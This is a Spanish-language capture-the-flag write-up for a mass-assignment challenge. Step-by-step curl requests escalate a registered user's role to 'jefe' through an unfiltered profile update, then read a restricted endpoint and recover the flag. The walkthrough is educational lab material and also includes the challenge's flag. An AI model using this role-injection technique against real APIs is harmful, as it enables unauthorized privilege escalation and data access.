---
title: "api-turnos-mass-assignment"
tags: [ctf, web, api, mass-assignment, broken-access-control, curl]
reto: "Tropical Adviento 20 - API chals.tropicalhunters.com:9017"
pieza: "20/24 - seguro"
---

# Reto 20 — API `chals.tropicalhunters.com:9017` (mass assignment)

| Dato | Valor |
|---|---|
| Categoría | Web / API |
| Técnica | Broken Access Control — Mass Assignment (OWASP API3:2023) |
| Objetivo | `chals.tropicalhunters.com:9017` |
| Flag | `TH{asignacion_masiva_te_hace_jefe_98}` |
| Pieza | 20/24 → **"seguro"** |

## Endpoints descubiertos

| Método | Ruta | Auth | Qué hace |
|---|---|---|---|
| `POST` | `/api/registro` | no | Crea usuario con `{usuario, clave}` y devuelve token |
| `GET` | `/api/perfil` | `X-Token` | Muestra el perfil |
| `POST` | `/api/perfil` | `X-Token` | Actualiza el perfil (aquí está el fallo) |
| `GET` | `/api/turnos` | `X-Token` | Solo para el jefe |

## Recordatorio: `POST` vs `GET` en curl

| | POST | GET |
|---|---|---|
| Método | `-X POST` | `-X GET` |
| Datos | `-d '{"campo":"valor"}'` (va en el body) | Sin `-d` (nunca mezclar: `-d` hace que curl cambie a POST) |
| Auth | `-H "X-Token: TOKEN"` | `-H "X-Token: TOKEN"` |

## Pasos

1. **Registrarse** para obtener un token:

```bash
curl -X POST -d '{"usuario":"test3","clave":"test3"}' \
  http://chals.tropicalhunters.com:9017/api/registro
```

```json
{"token": "bcc4c03c2e17aa058007d7b5aa2d6faa", "rol": "elfo", "mensaje": "bienvenido al taller, elfo nuevo"}
```

2. **Confirmar el perfil:**

```bash
curl -X GET "http://chals.tropicalhunters.com:9017/api/perfil" \
  -H "X-Token: bcc4c03c2e17aa058007d7b5aa2d6faa"
```

```json
{"usuario": "test3", "rol": "elfo", "nombre_festivo": "", "nota": "recien contratado"}
```

3. **Explotar mass assignment.** El servidor acepta el campo `rol` sin validarlo:

```bash
curl -X POST "http://chals.tropicalhunters.com:9017/api/perfil" \
  -H "X-Token: bcc4c03c2e17aa058007d7b5aa2d6faa" \
  -d '{"rol":"admin"}'
```

```json
{"actualizado": ["rol"], "rol": "admin", "nota": "recien contratado"}
```

4. **Primer intento fallido.** `admin` no sirve porque el check compara contra el literal `"jefe"`:

```bash
curl -X GET "http://chals.tropicalhunters.com:9017/api/turnos" \
  -H "X-Token: bcc4c03c2e17aa058007d7b5aa2d6faa"
```

```json
{"error": "solo el jefe ve el rol de guardias"}
```

5. **Corregir el rol a `jefe` y acceder a los turnos:**

```bash
curl -X POST "http://chals.tropicalhunters.com:9017/api/perfil" \
  -H "X-Token: bcc4c03c2e17aa058007d7b5aa2d6faa" \
  -d '{"rol":"jefe"}'

curl -X GET "http://chals.tropicalhunters.com:9017/api/turnos" \
  -H "X-Token: bcc4c03c2e17aa058007d7b5aa2d6faa"
```

Respuesta:

```json
{
  "tablero_de_guardias": [
    {"fecha": "21 dic", "detalle": "Elfo guardia: Tinsel", "estado": "cubierto"},
    {"fecha": "22 dic", "detalle": "Elfo guardia: Pixel", "estado": "cubierto"},
    {"fecha": "23 dic", "detalle": "Elfo guardia: Brillo", "estado": "cubierto"},
    {"fecha": "24 dic 00:00", "detalle": "Elfo guardia: (nadie)", "estado": "VACIO <- la noche de la fuga"}
  ],
  "aviso": "La guardia del 24 a medianoche quedo vacia. Asi se fugaron.",
  "flag": "TH{asignacion_masiva_te_hace_jefe_98}",
  "pieza": "Pieza 20/24: seguro"
}
```

## Ejemplos extra de peticiones (curl)

Casos reales probados contra la API, con y sin autorización:

```bash
BASE="http://chals.tropicalhunters.com:9017"
TOKEN="bcc4c03c2e17aa058007d7b5aa2d6faa"
```

| Caso | Método | Auth | Resultado |
|---|---|---|---|
| Perfil sin token | `GET /api/perfil` | no | `{"error": "token invalido o ausente"}` |
| Perfil con token falso | `GET /api/perfil` | `X-Token: abc123` | `{"error": "token invalido o ausente"}` |
| Turnos sin token | `GET /api/turnos` | no | `{"error": "token invalido o ausente"}` |
| Actualizar perfil sin token | `POST /api/perfil` | no | `{"error": "token invalido o ausente"}` |
| Actualizar varios campos | `POST /api/perfil` | sí | actualiza `nombre_festivo`, `nota` y `rol` |

**GET con token correcto (cabecera de autorización):**

```bash
curl -X GET "$BASE/api/perfil" \
  -H "X-Token: $TOKEN"
```

**GET sin token (debe fallar):**

```bash
curl -X GET "$BASE/api/perfil"
# {"error": "token invalido o ausente"}
```

**GET con token inválido (debe fallar):**

```bash
curl -X GET "$BASE/api/perfil" \
  -H "X-Token: abc123"
# {"error": "token invalido o ausente"}
```

**POST con token y varios campos en el body:**

```bash
curl -X POST "$BASE/api/perfil" \
  -H "X-Token: $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"nombre_festivo":"Tinsel","nota":"probando","rol":"elfo"}'
```

```json
{"actualizado": ["nombre_festivo", "nota", "rol"], "rol": "elfo", "nota": "probando"}
```

**POST sin token (debe fallar):**

```bash
curl -X POST "$BASE/api/perfil" \
  -H "Content-Type: application/json" \
  -d '{"rol":"jefe"}'
# {"error": "token invalido o ausente"}
```

**Error común: `-d` en un GET.** `curl` cambia el método a `POST` si se usa `-d`:

```bash
# MAL: esto realmente envía un POST
curl -X GET "$BASE/api/perfil" -H "X-Token: $TOKEN" -d '{"rol":"jefe"}'

# BIEN: GET sin body
curl -X GET "$BASE/api/perfil" -H "X-Token: $TOKEN"
```

**Registro (no necesita token) con `Content-Type`:**

```bash
curl -X POST "$BASE/api/registro" \
  -H "Content-Type: application/json" \
  -d '{"usuario":"test3","clave":"test3"}'
# {"token": "...", "rol": "elfo", "mensaje": "bienvenido al taller, elfo nuevo"}
# Si el usuario ya existe: {"error": "ese usuario ya existe"}
```

## Resultado

```
TH{asignacion_masiva_te_hace_jefe_98}
Pieza 20/24: seguro
```

## Lección

> [!success]
> Si un endpoint de actualización de perfil acepta cualquier campo del JSON (incluido `rol`), es **mass assignment**: se puede escalar privilegio enviando el campo que el servidor debería filtrar. Y si el chequeo de autorización usa un literal (`"jefe"`), hay que probar los roles exactos que espera, no solo `"admin"`.
